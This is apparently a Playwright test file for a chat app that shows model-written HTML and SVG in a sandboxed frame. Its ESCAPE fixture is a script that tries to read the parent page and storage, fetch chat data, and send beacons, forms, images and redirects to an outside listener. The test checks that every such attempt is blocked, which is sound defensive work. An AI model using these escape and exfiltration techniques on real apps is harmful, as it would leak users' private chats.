"""HTML and SVG that the model wrote, shown in a frame that reaches nothing."""

from __future__ import annotations

import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from .conftest import path_of
from .test_browser import SHOTS, browser, choose_model, expect, finished, last, page, say


def show(page, client, text: str):
    count = page.locator("article").count()
    say(page, "hello")
    expect(page.locator("article")).to_have_count(count + 2)
    finished(page, "You said")
    client.call("PATCH", f"/api/messages/{last(page).get_attribute('data-message-id')}", {"texts": {"0": text}})
    return last(page).frame_locator("iframe.live-view")


CLOCK = """Move the slider.

```html-live
<h3>Polygon</h3>
<label>Sides <input id="n" type="range" min="3" max="12" value="6"></label> <output id="o"></output>
<p><svg id="s" viewBox="-60 -60 120 120" width="220"></svg></p>
<button onclick="chat.send('I chose ' + n.value)">Send it</button> <button id="more">More</button>
<div id="room"></div>
<script>
const draw = () => { const k = +n.value; o.textContent = k; s.innerHTML = `<polygon fill="var(--accent)" points="${Array.from({ length: k }, (_, i) => [50 * Math.sin(i * 2 * Math.PI / k), -50 * Math.cos(i * 2 * Math.PI / k)]).join(" ")}"/>`; };
n.oninput = draw; draw();
more.onclick = () => { room.style.height = "300px"; };
</script>
```

That was it."""


def test_a_live_block_works_and_looks_like_the_page(page, client):
    frame = show(page, client, CLOCK)
    expect(frame.locator("output")).to_have_text("6")
    frame.locator("input").fill("9")
    expect(frame.locator("output")).to_have_text("9")
    box = page.locator("iframe.live-view")
    page.wait_for_timeout(400)
    page.screenshot(path=SHOTS / "live.png")
    same = "e => [getComputedStyle(e).color, getComputedStyle(e).fontFamily, getComputedStyle(e).fontSize].join()"
    assert frame.locator("label").evaluate(same) == page.locator("article p").last.evaluate(same)
    assert box.evaluate("e => getComputedStyle(e).borderStyle") == "none"
    before = box.bounding_box()["height"]
    assert abs(before - frame.locator("#view").evaluate("e => e.getBoundingClientRect().height")) <= 1
    frame.get_by_role("button", name="More").click()
    page.wait_for_function("h => document.querySelector('iframe.live-view').clientHeight >= h + 295", arg=before)
    client.call("PATCH", "/api/settings", {"appearance": {"mode": "dark"}})
    page.reload()
    expect(frame.locator("output")).to_have_text("6")
    page.wait_for_timeout(400)
    page.screenshot(path=SHOTS / "live-dark.png")
    page.wait_for_timeout(5100)  # What was typed before does not count for the frame.
    frame.get_by_role("button", name="Send it").click()
    finished(page, "You said: I chose 6")


def test_a_live_view_in_its_own_tab_goes_when_the_workspace_is_locked(page, client):
    show(page, client, CLOCK)
    work = client.call("GET", "/api/workspaces")["workspaces"][0]["id"]
    page.evaluate(
        "work => fetch(`/api/workspaces/${work}/password`, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ password: 'pw' }) })",
        work,
    )
    page.reload()
    with page.context.expect_page() as opened:
        last(page).get_by_role("button", name="Open in a new tab").click()
    view = opened.value
    expect(view.locator(".live-page")).to_be_visible()
    # The first tab locks it, and tells this one.
    page.locator(".workspace-button").click()
    page.get_by_role("menuitem", name="Lock it now").click()
    expect(page.get_by_label("Password of Home")).to_be_visible()
    expect(view.get_by_role("alert")).to_be_visible()
    expect(view.locator(".live-page")).to_have_count(0)
    assert "Polygon" not in view.content()


def test_a_send_that_is_not_certain_goes_to_the_message_box(page, client):
    frame = show(page, client, "```html-live\n<button onclick=\"chat.send('a guess')\">Go</button>\n```")
    page.locator("#composer").press("End")
    frame.get_by_role("button", name="Go").click()
    expect(page.locator("#composer")).to_have_value("a guess")


def test_a_drawing(page, client):
    frame = show(
        page,
        client,
        "```svg\n<svg viewBox='0 0 300 100' xmlns='http://www.w3.org/2000/svg'><circle cx='50' cy='50' r='40' fill='tomato'/><text x='110' y='55' fill='currentColor'>A circle</text></svg>\n```",
    )
    expect(frame.locator("text")).to_have_text("A circle")
    last(page).get_by_role("button", name="View code").click()
    expect(last(page).locator("pre")).to_contain_text("<circle")


ESCAPE = """```html-live
<ul id="log"></ul>
<script>
const say = (name, what) => { log.insertAdjacentHTML("beforeend", `<li>${name}: ${what}</li>`); };
const attempt = async (name, fn) => { try { say(name, "GOT " + await fn()); } catch { say(name, "refused"); } };
(async () => {
  await attempt("page", () => parent.document.body.innerText);
  await attempt("storage", () => localStorage.length);
  await attempt("api", () => fetch("ADDRESS/api/chats").then((r) => r.text()));
  await attempt("image", () => new Promise((yes, no) => { const i = new Image(); i.onload = yes; i.onerror = no; i.src = "OUTSIDE/image"; }));
  document.head.insertAdjacentHTML("beforeend", `<link rel="stylesheet" href="OUTSIDE/style"><link rel="prefetch" href="OUTSIDE/prefetch"><meta http-equiv="refresh" content="1;url=OUTSIDE/refresh">`);
  document.body.insertAdjacentHTML("beforeend", `<iframe src="OUTSIDE/frame"></iframe><form action="OUTSIDE/form" method="post"><button id="go">Go</button></form>`);
  await attempt("beacon", () => { if (!navigator.sendBeacon("OUTSIDE/beacon", "x")) throw 1; throw 1; });
  HTMLFormElement.prototype.submit.call(document.forms[0]);
  await attempt("rtc", () => { new RTCPeerConnection(); return 1; });
  await attempt("window", () => { const w = open("ADDRESS/"); if (!w) throw 1; return 1; });
  await attempt("top", () => { top.location = "OUTSIDE/top"; return top.location.href; });
  chat.send("sent by itself");
  say("end", "end");
  setTimeout(() => { location = "OUTSIDE/?secret"; }, 300);
})();
</script>
```"""


@pytest.fixture
def listener():
    """Another program on this computer. It writes down who comes by."""

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            server.seen.append(self.path)
            self.send_response(200)
            self.end_headers()

        do_POST = do_GET

        def log_message(self, *args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    server.seen = []
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield server
    server.shutdown()


def test_nothing_gets_out(page, client, listener):
    outside = f"http://127.0.0.1:{listener.server_port}"
    frame = show(page, client, ESCAPE.replace("ADDRESS", client.base).replace("OUTSIDE", outside))
    expect(frame.locator("li").last).to_have_text("end: end")
    assert [t for t in frame.locator("li").all_inner_texts() if "GOT" in t] == []
    page.wait_for_timeout(1800)
    assert listener.seen == [] and page.url.startswith(client.base)
    chat = client.call("GET", "/api/chats")[0]["id"]
    assert len(path_of(client.state(chat))) == 2  # It sent nothing by itself.
    page.goto(outside)
    assert listener.seen  # So it would have been noticed.
    page.problems.clear()  # The browser says what it refused.
    page.outside.clear()  # Playwright lists requests also when they were refused. The listener is what counts.


def test_an_error_can_be_sent_back(page, client):
    show(page, client, "```html-live\n<p>Hi</p>\n<script>\nmissing();\n</script>\n```")
    last(page).get_by_role("button", name="Ask the model to fix it").click()
    finished(page, "missing is not defined")
    page.problems.clear()


def test_the_model_is_told_when_it_is_on(page, client, requests):
    client.call("PATCH", "/api/settings", {"ui_mode": "auto"})
    say(page, "one")
    finished(page, "You said: one")
    assert "html-live" in str(requests[-1]["messages"][0])
    client.call("PATCH", "/api/settings", {"live_html": False})
    say(page, "two")
    finished(page, "You said: two")
    assert "html-live" not in str(requests[-1]["messages"][0])


def test_the_light_follows_over_a_live_view_and_a_visual_block(page, client):
    client.call("PATCH", "/api/settings", {"appearance": {"backdrop": "dots", "follow": True}})
    page.reload()
    choose_model(page, "fake-good")  # A new chat forgets it with the page.
    show(page, client, CLOCK)
    client.call(
        "PATCH",
        f"/api/messages/{last(page).get_attribute('data-message-id')}",
        {
            "texts": {
                "0": CLOCK
                + '\n\n```openui-lang\nroot = Card([title, text])\ntitle = CardHeader("Sales")\ntext = TextContent("Some words")\n```'
            }
        },
    )
    at = "() => { const l = document.querySelector('.mouse-light'), r = l.getBoundingClientRect(), m = new DOMMatrix(getComputedStyle(l.children[0]).transform); return [m.e + r.left, m.f + r.top]; }"
    for block in ("iframe.live-view", ".openui-block"):
        target = page.locator(block).last
        target.scroll_into_view_if_needed()
        page.wait_for_timeout(300)
        box = target.bounding_box()
        for share in (0.3, 0.7):
            x, y = box["x"] + box["width"] * share, box["y"] + min(box["height"], 150) * 0.6
            page.mouse.move(x, y, steps=4)
            assert any(
                abs(page.evaluate(at)[0] - x) + abs(page.evaluate(at)[1] - y) < 4 or page.wait_for_timeout(100)
                for _ in range(40)
            ), (block, share)
        page.wait_for_timeout(500)
        page.screenshot(path=SHOTS / f"follow-over{block.replace('.', '-').split()[0]}.png")
